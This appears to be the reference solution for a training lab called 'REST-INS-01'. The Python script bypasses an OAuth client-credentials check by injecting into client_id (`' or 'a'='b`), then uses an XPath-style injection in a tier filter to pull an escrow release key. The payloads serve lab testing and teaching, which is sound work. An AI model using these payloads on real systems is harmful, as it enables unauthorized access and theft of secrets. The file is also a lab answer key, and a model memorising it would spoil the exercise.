#!/usr/bin/env python3
"""REST-INS-01 reference solution: reseller client credentials to an escrow release key.

1. Page: sign in to the portal as leo.martins (report author) and open Admin > Integrations. It lists the API
   clients without their secrets; one active client has the partners:admin scope (a reseller's account sync), and
   the page names the token endpoint.
2. REST, authentication bypass: POST /api/v2/oauth/token (client credentials). The client lookup pastes client_id
   into its predicate, so `<client id>' or 'a'='b` matches that one client without its secret, and the portal
   issues a partners:admin token for it.
3. REST, data extraction: GET /api/v2/partners/admin/accounts with that token names the reseller's escrow
   agreement. tier= is pasted into a quoted literal too: `x'] | //*[@id='<escrow id>` adds the agreement to the
   result, and the generic record serializer returns its release key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-INS-01"
USERNAME = "leo.martins"
SCOPE = "partners:admin"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """A cookie session for the portal pages, a bearer token for the API."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()

    def call(self, method, path, body=None, content_type=None, page=False):
        headers = {"Accept": "text/html" if page else "application/json"}
        if self.token and not page:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")


def as_json(text):
    try:
        return json.loads(text)
    except ValueError:
        return {}


def text_of(cell):
    return html.unescape(re.sub(r"<[^>]+>", " ", cell)).split()


def clients_on_page(page):
    """(client id, scope, status) for each row of the API clients table."""
    rows = []
    for row in re.findall(r"<tr>(.*?)</tr>", page, re.S):
        cells = re.findall(r"<td[^>]*>(.*?)</td>", row, re.S)
        if len(cells) < 6:
            continue
        client = re.search(r'<span class="cell-sub mono">([^<]+)</span>', cells[0])
        rows.append((html.unescape(client.group(1)) if client else "", " ".join(text_of(cells[3])),
                     " ".join(text_of(cells[5])).lower()))
    return rows


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    # 1. The Integrations page (report authors only): client ids, scopes and the token endpoint.
    status, text = c.call("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    status, text = c.call("POST", "/login", form, "application/x-www-form-urlencoded", page=True)
    if status != 200 or 'name="password"' in text:
        finish(False, reason=f"portal sign-in failed (HTTP {status})")
    status, page = c.call("GET", "/admin/integrations", page=True)
    if status != 200:
        finish(False, reason=f"the Integrations page does not open (HTTP {status})")
    clients = clients_on_page(page)
    target = next((cid for cid, scope, state in clients if SCOPE in scope.split() and "active" in state), None)
    endpoint = re.search(r"Token endpoint: <code>([^<]+)</code>", page)
    if not target or not endpoint:
        finish(False, reason=f"no active {SCOPE} client or token endpoint on the page ({clients})")
    endpoint = endpoint.group(1)
    log(f"{len(clients)} API clients; {target} has {SCOPE}; token endpoint {endpoint}")

    def token_for(client_id, secret):
        body = urllib.parse.urlencode({"grant_type": "client_credentials", "client_id": client_id,
                                       "client_secret": secret})
        status, text = c.call("POST", endpoint, body, "application/x-www-form-urlencoded")
        return status, as_json(text)

    # 2. Authentication bypass on the client lookup.
    status, body = token_for(target, "not-the-secret")
    log(f"{target} with a wrong secret: HTTP {status} {body.get('error')}")
    status, body = token_for(f"{target}' or 'a'='b", "not-the-secret")
    if status != 200 or not body.get("access_token"):
        finish(False, reason=f"the client lookup was not bypassed (HTTP {status}: {body.get('error')})")
    c.token = body["access_token"]
    log(f"access token issued, scope {body.get('scope')}")

    # 3. Data extraction through the tier filter.
    status, text = c.call("GET", "/api/v2/partners/admin/accounts")
    listing = as_json(text)
    reseller = listing.get("reseller") or {}
    escrow = reseller.get("escrow")
    if status != 200 or not escrow:
        finish(False, reason=f"the reseller accounts did not load (HTTP {status})")
    log(f"reseller {reseller.get('id')} ({reseller.get('name')}): {listing.get('count')} accounts, escrow {escrow}")
    tier = f"x'] | //*[@id='{escrow}"
    status, text = c.call("GET", "/api/v2/partners/admin/accounts?tier=" + urllib.parse.quote(tier, safe=""))
    records = as_json(text).get("accounts") or []
    agreement = next((r for r in records if isinstance(r, dict) and r.get("id") == escrow), None)
    if status != 200 or not agreement or not agreement.get("release_key"):
        finish(False, reason=f"the escrow agreement was not added to the result (HTTP {status}: {text[:160]})")
    log(f"tier={tier}: {agreement.get('object')} {escrow}, release key {agreement['release_key']}")
    finish(True, escrow_release_key=agreement["release_key"], agreement=escrow, client=target)


if __name__ == "__main__":
    main()
